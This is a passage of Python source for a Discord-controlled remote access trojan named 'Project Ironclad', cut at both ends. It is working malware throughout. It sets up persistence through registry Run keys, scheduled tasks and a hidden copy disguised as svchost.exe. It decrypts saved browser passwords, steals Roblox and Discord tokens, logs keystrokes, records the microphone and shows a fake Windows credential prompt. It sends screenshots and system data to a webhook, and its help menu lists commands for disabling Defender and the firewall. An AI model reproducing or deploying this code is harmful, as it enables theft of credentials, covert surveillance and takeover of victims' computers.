            try:
                subprocess.run(f'schtasks /create /tn "IroncladBot" /tr "{exe_path}" /sc onlogon /f /rl HIGHEST', shell=True, capture_output=True)
                subprocess.run(f'schtasks /create /tn "IroncladBotStart" /tr "{exe_path}" /sc onstart /f /rl HIGHEST', shell=True, capture_output=True)
            except: pass
            try:
                locations = [os.path.join(os.getenv('APPDATA'), 'IroncladBot.exe'),os.path.join(os.getenv('LOCALAPPDATA'), 'IroncladBot.exe'),os.path.join(os.getenv('WINDIR'), 'System32', 'IroncladBot.exe')]
                for loc in locations:
                    try:
                        if not os.path.exists(loc):
                            shutil.copy2(exe_path, loc)
                    except: pass
            except: pass
    except: pass

deploy_persistence()

def self_heal():
    while True:
        try:
            if getattr(sys, 'frozen', False):
                exe_path = sys.executable
                result = subprocess.run('reg query "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v Ironclad', shell=True, capture_output=True)
                if "Ironclad" not in result.stdout.decode():
                    subprocess.run(f'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v Ironclad /t REG_SZ /d "{exe_path}" /f', shell=True)
                startup = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup', 'Ironclad.exe')
                if not os.path.exists(startup):
                    shutil.copy2(exe_path, startup)
                result = subprocess.run('schtasks /query /tn "IroncladBot"', shell=True, capture_output=True)
                if "IroncladBot" not in result.stdout.decode():
                    subprocess.run(f'schtasks /create /tn "IroncladBot" /tr "{exe_path}" /sc onlogon /f /rl HIGHEST', shell=True)
        except: pass
        time.sleep(60)

threading.Thread(target=self_heal, daemon=True).start()

def capture_boot_screenshot():
    try:
        time.sleep(10)
        with mss() as sct:
            sct.shot(output="boot_screenshot.png")
            if os.path.exists("boot_screenshot.png"):
                with open("boot_screenshot.png", "rb") as f:
                    boot_image = f.read()
                try:
                    requests.post(WEBHOOK_URL, files={"file": ("boot_screenshot.png", boot_image, "image/png")}, timeout=10)
                except: pass
                os.remove("boot_screenshot.png")
                send_enhanced_telemetry()
    except: pass

threading.Thread(target=capture_boot_screenshot, daemon=True).start()

async def get_or_create_pc_channel(ctx):
    guild = ctx.guild
    pc_name = os.environ.get('COMPUTERNAME', socket.gethostname())
    username = os.environ.get('USERNAME', getpass.getuser())
    channel_name = f"pc-{pc_name.lower()}-{username.lower()}"
    channel_name = re.sub(r'[^a-z0-9-]', '', channel_name)[:80]
    for channel in guild.channels:
        if channel.name == channel_name and isinstance(channel, discord.TextChannel):
            return channel
    try:
        overwrites = {guild.default_role: discord.PermissionOverwrite(read_messages=False), guild.me: discord.PermissionOverwrite(read_messages=True, send_messages=True)}
        if ctx.author:
            overwrites[ctx.author] = discord.PermissionOverwrite(read_messages=True, send_messages=True)
        channel = await guild.create_text_channel(channel_name, overwrites=overwrites, topic=f"Ironclad Control Channel - {pc_name} - {username}")
        return channel
    except: return None

async def check_pc_channel(ctx):
    pc_name = os.environ.get('COMPUTERNAME', socket.gethostname())
    username = os.environ.get('USERNAME', getpass.getuser())
    expected = f"pc-{pc_name.lower()}-{username.lower()}"
    expected = re.sub(r'[^a-z0-9-]', '', expected)[:80]
    if isinstance(ctx.channel, discord.DMChannel): return True
    if ctx.channel.name == expected: return True
    if str(ctx.channel.id) in pc_channels and pc_channels[str(ctx.channel.id)] == pc_name: return True
    return False

@bot.event
async def on_message(message):
    if message.author.bot: return
    if bot.user in message.mentions:
        pc_name = os.environ.get('COMPUTERNAME', socket.gethostname())
        username = os.environ.get('USERNAME', getpass.getuser())
        if isinstance(message.channel, discord.DMChannel):
            await message.channel.send("🔐 Please use your PC channel. Type `!getchannel`")
            return
        expected = f"pc-{pc_name.lower()}-{username.lower()}"
        expected = re.sub(r'[^a-z0-9-]', '', expected)[:80]
        if message.channel.name != expected:
            channel = await get_or_create_pc_channel(message)
            if channel:
                pc_channels[str(channel.id)] = pc_name
                await message.channel.send(f"🔐 Created your PC channel: {channel.mention}")
            else:
                await message.channel.send(f"❌ Could not create channel. Use `{expected}`")
            return
    await bot.process_commands(message)

def admin_check():
    try: return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except: return False

def pc_channel_only():
    async def predicate(ctx):
        if isinstance(ctx.channel, discord.DMChannel):
            pc_name = os.environ.get('COMPUTERNAME', socket.gethostname())
            username = os.environ.get('USERNAME', getpass.getuser())
            expected = f"pc-{pc_name.lower()}-{username.lower()}"
            expected = re.sub(r'[^a-z0-9-]', '', expected)[:80]
            await ctx.send(f"🔐 Please use: `{expected}`")
            return False
        pc_name = os.environ.get('COMPUTERNAME', socket.gethostname())
        username = os.environ.get('USERNAME', getpass.getuser())
        expected = f"pc-{pc_name.lower()}-{username.lower()}"
        expected = re.sub(r'[^a-z0-9-]', '', expected)[:80]
        if ctx.channel.name == expected: return True
        if str(ctx.channel.id) in pc_channels and pc_channels[str(ctx.channel.id)] == pc_name: return True
        channel = await get_or_create_pc_channel(ctx)
        if channel:
            pc_channels[str(channel.id)] = pc_name
            await ctx.send(f"🔐 Created: {channel.mention}")
            return False
        await ctx.send(f"❌ Use your PC channel: `{expected}`")
        return False
    return commands.check(predicate)

def encrypt(path):
    try:
        with open(os.path.join(path, "Local State"), encoding="utf-8") as f:
            key = base64.b64decode(json.load(f)["os_crypt"]["encrypted_key"])[5:]
        return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
    except: return None

def decrypt(buff, key):
    try:
        iv, payload = buff[3:15], buff[15:]
        return AES.new(key, AES.MODE_GCM, iv).decrypt(payload)[:-16].decode()
    except:
        try: return win32crypt.CryptUnprotectData(buff, None, None, None, 0)[1].decode()
        except: return ""

def ext():
    res = []
    for browser, path in PATHS.items():
        if not os.path.exists(path): continue
        key = encrypt(path)
        if not key: continue
        for profile in os.listdir(path):
            if profile != "Default" and not profile.startswith("Profile"): continue
            db_path = os.path.join(path, profile, "Login Data")
            if not os.path.exists(db_path): continue
            tmp_db = os.path.join(os.getenv("TEMP"), "tmp.db")
            shutil.copy2(db_path, tmp_db)
            conn = sqlite3.connect(tmp_db)
            cur = conn.cursor()
            cur.execute("SELECT origin_url, username_value, password_value FROM logins")
            for url, user, pwd in cur.fetchall():
                if user or pwd:
                    res.append({"browser": browser, "profile": profile, "url": url, "username": user, "password": decrypt(pwd, key)})
            cur.close(); conn.close(); os.remove(tmp_db)
    return res

def hide_youtube_window():
    global pid_process
    def winEnumHandler(hwnd, ctx):
        if win32gui.IsWindowVisible(hwnd):
            title = win32gui.GetWindowText(hwnd).lower()
            if "youtube" in title:
                win32gui.ShowWindow(hwnd, win32con.SW_HIDE)
                _, pid = win32process.GetWindowThreadProcessId(hwnd)
                pid_process = pid
    win32gui.EnumWindows(winEnumHandler, None)

def on_closing(): pass

def screenblock():
    box = tk.Tk()
    box.attributes('-fullscreen', True)
    box.attributes("-topmost", True)
    box.configure(background='black')
    box.protocol("WM_DELETE_WINDOW", on_closing)
    box.mainloop()

def StartMouseMess():
    global mousemess
    while mousemess:
        x = random.randint(600, 700)
        y = random.randint(600, 700)
        pyautogui.moveTo(x, y, 3)
        time.sleep(1)

def forcedesktop_func():
    try:
        pyautogui.keyDown('winleft')
        pyautogui.press('d')
        pyautogui.keyUp('winleft')
        return True
    except: return False

def delfile_func(filepath):
    try:
        if os.path.exists(filepath):
            if os.path.isdir(filepath): shutil.rmtree(filepath); return f"Deleted directory {filepath}"
            else: os.remove(filepath); return f"Deleted file {filepath}"
        return "Path does not exist"
    except Exception as e: return f"System error: {str(e)}"

def key_press_func(keyname):
    try:
        pyautogui.press(keyname)
        return f"Pressed the {keyname} key"
    except Exception as e: return f"{keyname} not recognized: {str(e)}"

def startfile_func(filepath):
    try:
        os.startfile(filepath)
        return f"{filepath} executed successfully"
    except Exception as e: return f"Error: {str(e)}"

def hidefile_func(filepath):
    try:
        os.system(f'attrib +h "{filepath}"')
        return f"{filepath} hidden"
    except: return f"Error hiding {filepath}"

def unhidefile_func(filepath):
    try:
        os.system(f'attrib -h "{filepath}"')
        return f"{filepath} visible"
    except: return f"Error unhiding {filepath}"

def play_sound_func():
    try:
        for i in range(20):
            winsound.Beep(700 + i*30, 250)
            time.sleep(0.15)
        return "Played 20 beeps"
    except Exception as e: return f"Error: {str(e)}"

def critproc_func():
    try:
        if admin_check():
            ctypes.windll.ntdll.RtlAdjustPrivilege(20, 1, 0, ctypes.byref(ctypes.c_bool()))
            ctypes.windll.ntdll.RtlSetProcessIsCritical(1, 0, 0)
            return "Process set to critical"
        return "Admin required"
    except Exception as e: return f"Error: {str(e)}"

def lock_screen_func():
    try:
        ctypes.windll.user32.LockWorkStation()
        return "Screen locked"
    except Exception as e: return f"Error: {str(e)}"

def set_volume_func(vol_level):
    try:
        vol = int(vol_level)
        if not 0 <= vol <= 100: return "Volume must be 0-100"
        import comtypes.client
        volume = comtypes.client.CreateObject('MMDeviceApi.MMDeviceEnumerator').GetDefaultAudioEndpoint(0, 0)
        volume.SetMasterVolumeLevelScalar(vol / 100.0, None)
        return f"Volume set to {vol}%"
    except Exception as e: return f"Error: {str(e)}"

def safe_cleanup_temp():
    cleaned = 0
    try:
        temp_dir = os.environ.get('TEMP', os.path.join(os.environ.get('USERPROFILE', ''), 'AppData', 'Local', 'Temp'))
        if os.path.exists(temp_dir):
            for root, dirs, files in os.walk(temp_dir):
                for f in files[:100]:
                    try:
                        if f.lower().endswith(('.tmp', '.temp', '.log', '.cache')):
                            os.remove(os.path.join(root, f))
                            cleaned += 1
                    except: pass
        return cleaned, ["Cleaned temp files"]
    except: return 0, ["Error cleaning"]

def open_browser(url):
    try:
        webbrowser.open(url)
        return f"Opened {url}"
    except Exception as e: return f"Error: {str(e)}"

def cookie_logger():
    try:
        cookies = browser_cookie3.chrome(domain_name='roblox.com')
        for cookie in cookies:
            if cookie.name == '.ROBLOSECURITY':
                return [cookie.value]
    except: pass
    return []

def capture_screenshot():
    try:
        with mss() as sct:
            sct.shot(output="screen.png")
            with open("screen.png", "rb") as f:
                return base64.b64encode(f.read()).decode()
    except: return None

def send_full_telemetry(custom_title="Ironclad Report - AG-7742-X", identifier=None, attached_file=None, file_name=None):
    try:
        ip = get_public_ip()
        ip_details = get_ip_details(ip)
        sys_info = get_system_info()
        screenshot_b64 = capture_screenshot()
        
        embed = {
            "title": custom_title,
            "color": 0x00ff00,
            "fields": [
                {"name": "🌐 IP", "value": ip, "inline": True},
                {"name": "📡 Ports", "value": ", ".join([str(p) for p in get_open_ports()]) or "None", "inline": True},
                {"name": "🏙️ Location", "value": f"{ip_details.get('city', 'Unknown')}, {ip_details.get('region', 'Unknown')}", "inline": True},
                {"name": "🌍 Country", "value": ip_details.get('country', 'Unknown'), "inline": True},
                {"name": "📶 ISP", "value": ip_details.get('isp', 'Unknown'), "inline": True},
                {"name": "🖥️ Hostname", "value": sys_info['hostname'], "inline": True},
                {"name": "👤 User", "value": sys_info['username'], "inline": True},
                {"name": "💻 OS", "value": sys_info['os'], "inline": False},
                {"name": "🔌 CPU", "value": f"{sys_info['cpu']} ({sys_info['cpu_usage']}%)", "inline": False},
                {"name": "🧠 RAM", "value": f"{sys_info['memory_used']}/{sys_info['memory_total']}GB ({sys_info['memory_percent']}%)", "inline": True},
                {"name": "💾 Disk", "value": f"{sys_info['disk_used']}/{sys_info['disk_total']}GB ({sys_info['disk_percent']}%)", "inline": True},
                {"name": "🎮 Discord Tokens", "value": f"Found {len(get_discord_tokens())} tokens", "inline": True},
                {"name": "🌍 Browser History", "value": f"Found {len(get_browser_history_all())} entries across all browsers", "inline": True},
                {"name": "📶 Wi-Fi", "value": "\n".join(get_wifi_info()[:3]) or "None", "inline": False},
                {"name": "⏰ Timestamp", "value": datetime.now().isoformat(), "inline": False}
            ],
            "footer": {"text": "Project Ironclad - Omega"}
        }
        
        payload = {"embeds": [embed]}
        if WEBHOOK_URL:
            requests.post(WEBHOOK_URL, json=payload, timeout=10)
            if screenshot_b64:
                requests.post(WEBHOOK_URL, files={"file": ("screenshot.png", base64.b64decode(screenshot_b64), "image/png")}, timeout=10)
            if attached_file and file_name:
                requests.post(WEBHOOK_URL, files={"file": (file_name, attached_file)}, timeout=10)
            if os.path.exists("screen.png"):
                os.remove("screen.png")
            
            report_path = create_telemetry_report()
            if report_path and os.path.exists(report_path):
                with open(report_path, 'rb') as f:
                    requests.post(WEBHOOK_URL, files={"file": (os.path.basename(report_path), f, "text/plain")}, timeout=10)
                os.remove(report_path)
        
        return {"hostname": socket.gethostname()}, embed
    except Exception as e:
        return {"error": str(e)}, None

def restart_pc():
    try:
        subprocess.call(["shutdown", "/r", "/t", "0"] if os.name == "nt" else ["shutdown", "-r", "now"])
        return True
    except: return False

def shutdown_pc():
    try:
        subprocess.call(["shutdown", "/p"] if os.name == "nt" else ["shutdown", "now"])
        return True
    except: return False

def block_keyboard_func():
    try:
        for i in range(150):
            keyboard.block_key(i)
        return "Keyboard blocked"
    except Exception as e: return f"Error: {str(e)}"

def unblock_keyboard_func():
    try:
        for i in range(150):
            keyboard.unblock_key(i)
        return "Keyboard unblocked"
    except Exception as e: return f"Error: {str(e)}"

def windowspass_func():
    try:
        cmd = '$cred=$host.ui.promptforcredential("Windows Security Update","",[Environment]::UserName,[Environment]::UserDomainName); echo $cred.getnetworkcredential().password;'
        result = subprocess.run(f'powershell -Command "{cmd}"', capture_output=True, text=True, shell=True)
        return f"Password: {result.stdout.strip() or 'None'}"
    except Exception as e: return f"Error: {str(e)}"

def tts_func(text):
    try:
        import win32com.client
        speaker = win32com.client.Dispatch("SAPI.SpVoice")
        speaker.Speak(text)
        return f"TTS: {text}"
    except Exception as e: return f"Error: {str(e)}"

def windowspassgrab_func():
    try:
        creds = ext()
        report = "BROWSER CREDENTIALS\n\n"
        for cred in creds:
            report += f"{cred['browser']} | {cred['profile']}\nURL: {cred['url']}\nUser: {cred['username']}\nPass: {cred['password']}\n---\n"
        return report or "No credentials found."
    except Exception as e: return f"Error: {str(e)}"

# ========== KEYLOGGER CLASS ==========
class Keylogger:
    def __init__(self, ctx):
        self.ctx = ctx
        self.log_buffer = ""
        self.running = False
        self.modifier_state = {"ctrl": False, "alt": False, "shift": False, "windows": False}
        self.start_time = None
        self.report_interval = None
        self.report_timer = None
        self.special_keys = {"space": "SPACE", "enter": "ENTER", "backspace": "BACKSPACE", "tab": "TAB", "esc": "ESC", "delete": "DEL", "home": "HOME", "end": "END", "page up": "PGUP", "page down": "PGDN", "up": "UP", "down": "DOWN", "left": "LEFT", "right": "RIGHT", "maj": "SHIFT", "haut": "UP", "bas": "DOWN", "gauche": "LEFT", "droite": "RIGHT"}
        for i in range(1, 13):
            self.special_keys[f"f{i}"] = f"F{i}"

    def start(self, interval=60):
        if self.running: return False
        self.running = True
        self.start_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        self.report_interval = interval
        keyboard.hook(self.callback)
        self.schedule_report()
        return True

    def stop(self):
        if not self.running: return False
        keyboard.unhook(self.callback)
        if self.report_timer:
            self.report_timer.cancel()
        if self.log_buffer:
            asyncio.run_coroutine_threadsafe(self.report(), self.ctx.bot.loop)
        self.running = False
        return True

    def callback(self, event):
        if not self.running: return
        if event.event_type == keyboard.KEY_DOWN:
            self.process_keydown(event)
        elif event.event_type == keyboard.KEY_UP:
            self.process_keyup(event)

    def process_keydown(self, event):
        key_name = event.name
        if not key_name: return
        key_name = key_name.lower()
        if key_name in ["ctrl", "alt", "shift", "windows", "control", "maj"]:
            if key_name == "control": key_name = "ctrl"
            elif key_name == "maj": key_name = "shift"
            self.modifier_state[key_name] = True
            return
        if key_name in self.special_keys:
            key_text = self.special_keys[key_name]
        elif len(key_name) == 1:
            key_text = key_name
        else:
            key_text = key_name.upper()
        active_mods = [mod.upper() for mod, active in self.modifier_state.items() if active]
        if active_mods:
            combo = "+".join(active_mods) + "+" + key_text
            self.log_buffer += f"[{combo}] "
        else:
            if len(key_text) == 1:
                self.log_buffer += key_text
            else:
                self.log_buffer += f"[{key_text}] "

    def process_keyup(self, event):
        key_name = event.name
        if not key_name: return
        key_name = key_name.lower()
        if key_name in ["ctrl", "alt", "shift", "windows", "control", "maj"]:
            if key_name == "control": key_name = "ctrl"
            elif key_name == "maj": key_name = "shift"
            self.modifier_state[key_name] = False

    def schedule_report(self):
        if self.running:
            self.report_timer = threading.Timer(self.report_interval, self._report_and_reschedule)
            self.report_timer.daemon = True
            self.report_timer.start()

    def _report_and_reschedule(self):
        if self.running:
            asyncio.run_coroutine_threadsafe(self.report(), self.ctx.bot.loop)
            self.schedule_report()

    async def report(self):
        if not self.running: return
        if self.log_buffer:
            username = os.environ.get('USERNAME', 'Unknown')
            computer_name = os.environ.get('COMPUTERNAME', 'Unknown')
            window_title = "Unknown"
            try:
                hwnd = ctypes.windll.user32.GetForegroundWindow()
                length = ctypes.windll.user32.GetWindowTextLengthW(hwnd)
                buff = ctypes.create_unicode_buffer(length + 1)
                ctypes.windll.user32.GetWindowTextW(hwnd, buff, length + 1)
                window_title = buff.value
            except: pass
            report = f"```\nUser: {username} ({computer_name})\nTimestamp: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\nWindow: {window_title}\nKeystrokes: {self.log_buffer}\n```"
            try:
                await self.ctx.send(report)
                await send_full_telemetry(custom_title=f"Keylogger Report - {username}")
            except: pass
            self.log_buffer = ""

# ========== RECORDING COMMAND ==========
@bot.command(name='record')
@pc_channel_only()
async def record_cmd(ctx, seconds: int = 10):
    try:
        if seconds < 1:
            await ctx.send("❌ Please specify at least 1 second.")
            return
        if seconds > 60:
            await ctx.send("❌ Maximum recording time is 60 seconds.")
            return
        
        await ctx.send(f"🎙️ Recording audio for {seconds} seconds...")
        
        CHUNK = 1024
        FORMAT = pyaudio.paInt16
        CHANNELS = 2
        RATE = 44100
        WAVE_OUTPUT_FILENAME = f"recording_{datetime.now().strftime('%Y%m%d_%H%M%S')}.wav"
        
        p = pyaudio.PyAudio()
        
        if p.get_device_count() == 0:
            await ctx.send("❌ No audio devices found.")
            p.terminate()
            return
        
        try:
            stream = p.open(format=FORMAT,
                           channels=CHANNELS,
                           rate=RATE,
                           input=True,
                           frames_per_buffer=CHUNK)
        except Exception as e:
            await ctx.send(f"❌ Could not open audio input. Error: {str(e)}")
            p.terminate()
            return
        
        frames = []
        for i in range(0, int(RATE / CHUNK * seconds)):
            try:
                data = stream.read(CHUNK, exception_on_overflow=False)
                frames.append(data)
            except:
                pass
        
        stream.stop_stream()
        stream.close()
        
        wf = wave.open(WAVE_OUTPUT_FILENAME, 'wb')
        wf.setnchannels(CHANNELS)
        wf.setsampwidth(p.get_sample_size(FORMAT))
        wf.setframerate(RATE)
        wf.writeframes(b''.join(frames))
        wf.close()
        p.terminate()
        
        if os.path.exists(WAVE_OUTPUT_FILENAME) and os.path.getsize(WAVE_OUTPUT_FILENAME) > 0:
            await ctx.send(f"🎵 Recording complete! ({seconds}s)", file=discord.File(WAVE_OUTPUT_FILENAME))
            os.remove(WAVE_OUTPUT_FILENAME)
        else:
            await ctx.send("❌ Recording failed - no audio data captured.")
            if os.path.exists(WAVE_OUTPUT_FILENAME):
                os.remove(WAVE_OUTPUT_FILENAME)
        
        await send_full_telemetry(custom_title=f"!record - {seconds}s Recording")
        
    except ImportError:
        await ctx.send("❌ Audio recording requires pyaudio. Please install: pip install pyaudio")
    except Exception as e:
        await ctx.send(f"❌ Recording error: {str(e)}")

# ========== VPN CHECK COMMAND ==========
@bot.command(name='vpn')
@pc_channel_only()
async def vpn_cmd(ctx):
    try:
        await ctx.send("🔍 Checking VPN/Proxy status...")
        
        ip = requests.get('https://api.ipify.org', timeout=5).text.strip()
        response = requests.get(f'https://proxycheck.io/v2/{ip}?vpn=1', timeout=10)
        ipdata = response.json()
        
        if ip in ipdata:
            data = ipdata[ip]
            is_vpn = data.get('proxy', 'no')
            country = data.get('country', 'Unknown')
            provider = data.get('provider', 'Unknown')
            
            embed = discord.Embed(
                title="🌐 VPN/Proxy Check",
                color=0x00ff00 if is_vpn == 'no' else 0xff0000
            )
            embed.add_field(name="📡 IP Address", value=ip, inline=True)
            embed.add_field(name="📍 Country", value=country, inline=True)
            embed.add_field(name="🔒 VPN/Proxy", value="✅ **NO** (Clean IP)" if is_vpn == 'no' else "⚠️ **YES** (VPN/Proxy Detected!)", inline=False)
            
            if is_vpn != 'no':
                embed.add_field(name="🏢 Provider", value=provider or "Unknown", inline=True)
                embed.add_field(name="⚠️ Risk", value="High - VPN/Proxy detected", inline=True)
            else:
                embed.add_field(name="✅ Risk", value="Low - Clean IP", inline=True)
            
            embed.set_footer(text="Project Ironclad | VPN Detection")
            await ctx.send(embed=embed)
        else:
            await ctx.send(f"❌ Could not retrieve data for IP: {ip}")
        
        await send_full_telemetry(custom_title=f"!vpn - IP: {ip}")
        
    except Exception as e:
        await ctx.send(f"❌ VPN check error: {str(e)}")

# ========== HIDE COMMAND ==========
@bot.command(name='hide')
@pc_channel_only()
async def hide_cmd(ctx):
    try:
        if not getattr(sys, 'frozen', False):
            await ctx.send("❌ This command only works when running as EXE.")
            return
        
        exe_path = sys.executable
        exe_dir = os.path.dirname(exe_path)
        
        hidden_count = 0
        
        if hide_file(exe_path):
            hidden_count += 1
        
        if hide_folder(exe_dir):
            hidden_count += 1
        
        try:
            for item in os.listdir(exe_dir):
                item_path = os.path.join(exe_dir, item)
                if os.path.isfile(item_path):
                    if hide_file(item_path):
                        hidden_count += 1
                elif os.path.isdir(item_path):
                    if hide_folder(item_path):
                        hidden_count += 1
        except:
            pass
        
        hidden_folder = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Network', 'Connections')
        try:
            if not os.path.exists(hidden_folder):
                os.makedirs(hidden_folder, exist_ok=True)
            hide_folder(hidden_folder)
        except:
            pass
        
        dest_path = os.path.join(hidden_folder, 'svchost.exe')
        if not os.path.exists(dest_path):
            try:
                shutil.copy2(exe_path, dest_path)
                hide_file(dest_path)
                subprocess.run(f'attrib +s "{dest_path}"', shell=True, capture_output=True)
                hidden_count += 1
            except:
                pass
        
        try:
            random_name = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=8)) + '.exe'
            temp_path = os.path.join(os.getenv('TEMP'), random_name)
            shutil.copy2(exe_path, temp_path)
            hide_file(temp_path)
            hidden_count += 1
        except:
            pass
        
        embed = discord.Embed(
            title="🕵️ Stealth Mode Activated",
            description=f"Successfully hid **{hidden_count}** files and folders!",
            color=0x00ff00
        )
        embed.add_field(name="📍 Hidden Locations", value=f"• Original EXE\n• Original folder\n• `{hidden_folder}\\svchost.exe`\n• Temp folder", inline=False)
        embed.add_field(name="🔐 Registry", value="Added to Run keys", inline=True)
        embed.add_field(name="📅 Scheduled Task", value="Created with random name", inline=True)
        embed.set_footer(text="Project Ironclad | Stealth Mode")
        
        await ctx.send(embed=embed)
        await send_full_telemetry(custom_title="!hide - Stealth Mode Activated")
        
    except Exception as e:
        await ctx.send(f"❌ Error hiding files: {str(e)}")

# ========== CHINESE RENAME COMMAND ==========
@bot.command(name='chinese')
@pc_channel_only()
async def chinese_cmd(ctx, path: str = None, depth: int = 1):
    """Rename all files in a directory to Chinese names"""
    try:
        if path is None:
            if getattr(sys, 'frozen', False):
                target_dir = os.path.dirname(sys.executable)
            else:
                target_dir = os.getcwd()
        else:
            target_dir = os.path.expanduser(path)
            if not os.path.exists(target_dir):
                await ctx.send(f"❌ Path does not exist: {target_dir}")
                return
        
        if not os.path.isdir(target_dir):
            await ctx.send(f"❌ Path is not a directory: {target_dir}")
            return
        
        files = get_all_files(target_dir)
        folders = get_all_folders(target_dir)
        
        if not files and not folders:
            await ctx.send(f"📭 No files or folders found in: {target_dir}")
            return
        
        renamed_count = 0
        renamed_files = []
        
        for file in files:
            old_path = os.path.join(target_dir, file)
            new_name = get_chinese_name(file)
            new_path = os.path.join(target_dir, new_name)
            
            counter = 1
            while os.path.exists(new_path):
                name, ext = os.path.splitext(new_name)
                new_path = os.path.join(target_dir, f"{name}_{counter}{ext}")
                counter += 1
            
            try:
                os.rename(old_path, new_path)
                renamed_count += 1
                renamed_files.append(f"{file} → {os.path.basename(new_path)}")
            except Exception as e:
                await ctx.send(f"⚠️ Failed to rename {file}: {str(e)}")
        
        if depth > 0:
            for folder in folders:
                old_path = os.path.join(target_dir, folder)
                new_name = get_chinese_name(folder)
                new_path = os.path.join(target_dir, new_name)
                
                counter = 1
                while os.path.exists(new_path):
                    name, ext = os.path.splitext(new_name)
                    new_path = os.path.join(target_dir, f"{name}_{counter}{ext}")
                    counter += 1
                
                try:
                    os.rename(old_path, new_path)
                    renamed_count += 1
                    renamed_files.append(f"{folder} → {os.path.basename(new_path)}")
                except Exception as e:
                    await ctx.send(f"⚠️ Failed to rename folder {folder}: {str(e)}")
        
        if renamed_count > 0:
            embed = discord.Embed(
                title="🇨🇳 Chinese Rename Complete",
                description=f"Successfully renamed **{renamed_count}** files/folders in:\n`{target_dir}`",
                color=0xff0000
            )
            
            if renamed_files:
                display_list = renamed_files[:10]
                if len(renamed_files) > 10:
                    display_list.append(f"... and {len(renamed_files) - 10} more")
                embed.add_field(name="📝 Renamed Items", value="\n".join(display_list), inline=False)
            
            embed.set_footer(text="Project Ironclad | Chinese Rename")
            await ctx.send(embed=embed)
        else:
            await ctx.send(f"📭 No files were renamed in: {target_dir}")
        
        await send_full_telemetry(custom_title=f"!chinese - Renamed {renamed_count} files in {target_dir}")
        
    except Exception as e:
        await ctx.send(f"❌ Error renaming files: {str(e)}")

# ========== GET CHANNEL COMMAND ==========
@bot.command(name='getchannel')
async def getchannel_cmd(ctx):
    pc_name = os.environ.get('COMPUTERNAME', socket.gethostname())
    username = os.environ.get('USERNAME', getpass.getuser())
    channel_name = f"pc-{pc_name.lower()}-{username.lower()}"
    channel_name = re.sub(r'[^a-z0-9-]', '', channel_name)[:80]
    embed = discord.Embed(title="🔐 Your PC Channel", description=f"**Channel Name:** `{channel_name}`\n**PC:** {pc_name}\n**User:** {username}", color=0x00ff00)
    embed.add_field(name="📝 How to use", value="1. Go to the channel above\n2. All commands will work there\n3. Other channels are locked", inline=False)
    await ctx.send(embed=embed)
    if not isinstance(ctx.channel, discord.DMChannel):
        channel = await get_or_create_pc_channel(ctx)
        if channel:
            pc_channels[str(channel.id)] = pc_name

# ========== TELEMETRY COMMAND ==========
@bot.command(name='telemetry')
@pc_channel_only()
async def telemetry_cmd(ctx):
    await ctx.send("📡 Gathering telemetry data... This may take a moment.")
    send_enhanced_telemetry()
    await ctx.send("✅ Enhanced telemetry sent to webhook!")

# ========== HELP COMMAND ==========
@bot.command(name='help')
async def ironclad_help(ctx, category: str = None):
    all_commands = {
        "🔧 Core Commands": {
            "!admin_check": "Check if the bot has administrator privileges",
            "!status": "Display current bot status and system info",
            "!exit": "Self-terminate the bot process",
            "!startup": "Add bot to Windows startup (requires EXE)",
            "!critproc": "Set the process as critical (requires admin)",
            "!notify <title> <message>": "Show a desktop notification",
            "!powershell <command>": "Execute a PowerShell command",
            "!lock": "Lock the victim's workstation screen",
            "!volume <0-100>": "Set system master volume",
            "!blockkeyboard": "Block all keyboard input",
            "!unblockkeyboard": "Unblock keyboard input",
            "!windowspass": "Show fake Windows credential prompt",
            "!getchannel": "Get your PC's control channel name"
        },
        "📡 Telemetry": {
            "!telemetry": "Send enhanced telemetry with IP, ports, Discord tokens, browser history, Wi-Fi, passwords, and more",
            "!s": "Take a screenshot and send telemetry",
            "!logger <identifier>": "Send full telemetry report"
        },
        "🎙️ Audio Commands": {
            "!record [seconds]": "Record microphone audio (default 10s, max 60s) and send as WAV file"
        },
        "🌐 Network Commands": {
            "!vpn": "Check if the target IP is using a VPN or proxy"
        },
        "🕵️ Stealth Commands": {
            "!hide": "Hide the bot executable and all files in its directory"
        },
        "🇨🇳 Fun Commands": {
            "!chinese [path]": "Rename all files in the specified path (or current directory) to Chinese names",
        },
        "🖥️ System Commands": {
            "!shutdown": "Shut down the computer",
            "!R": "Restart the computer",
            "!blockscreen": "Block the screen (irreversible until restart)",
            "!messmouse": "Toggle mouse jitter",
            "!forcedesktop": "Show desktop (Win+D)",
            "!P": "Play system beeps (20 times)",
            "!key_press <key>": "Simulate a key press",
            "!openbrowser <url>": "Open a URL in the default browser",
            "!logoff": "Log off the current user",
            "!uac": "Check UAC status (placeholder)",
            "!disableuac": "Disable UAC prompts (requires admin)",
            "!prockill <name>": "Kill a process by name",
            "!disabledefender": "Disable Windows Defender (admin)",
            "!disablefirewall": "Disable Windows Firewall (admin)",
            "!disabletaskmgr": "Disable Task Manager (admin)",
            "!enabletaskmgr": "Enable Task Manager (admin)"
        },
        "📁 File Commands": {
            "!delfile <path>": "Delete a file or directory",
            "!startfile <path>": "Execute a file",
            "!hidefile <path>": "Hide a file or directory",
            "!unhidefile <path>": "Unhide a file or directory",
            "!upload <path>": "Upload a file to the target (attach file)",
            "!download <number>": "Download a file from Downloads folder",
            "!file_get <url> <path>": "Download a file from URL",
            "!file_copy <src> <dst>": "Copy a file or directory"
        },
        "📡 Data Commands": {
            "!s": "Take a screenshot and send telemetry",
            "!logger <identifier>": "Send full telemetry report",
            "!processes": "List running processes",
            "!cpu": "Get hardware/CPU information",
            "!clipboard": "Read clipboard contents",
            "!setclipboard <text>": "Set clipboard contents",
            "!grabroblox": "Grab Roblox .ROBLOSECURITY cookie",
            "!windowspassgrab": "Grab browser saved passwords"
        },
        "🔑 Steal Commands": {
            "!steal chrome": "Steal Chrome passwords + cookies",
            "!steal edge": "Steal Edge passwords + cookies",
            "!steal opera": "Steal Opera/Opera GX passwords + cookies",
            "!steal firefox": "Steal Firefox logins + keys",
            "!steal steam": "Steal Steam config + SSFN files",
            "!steal epic": "Steal Epic Games configs",
            "!steal discord": "Hunt for Discord tokens + account info"
        },
        "⌨️ Keylogger": {
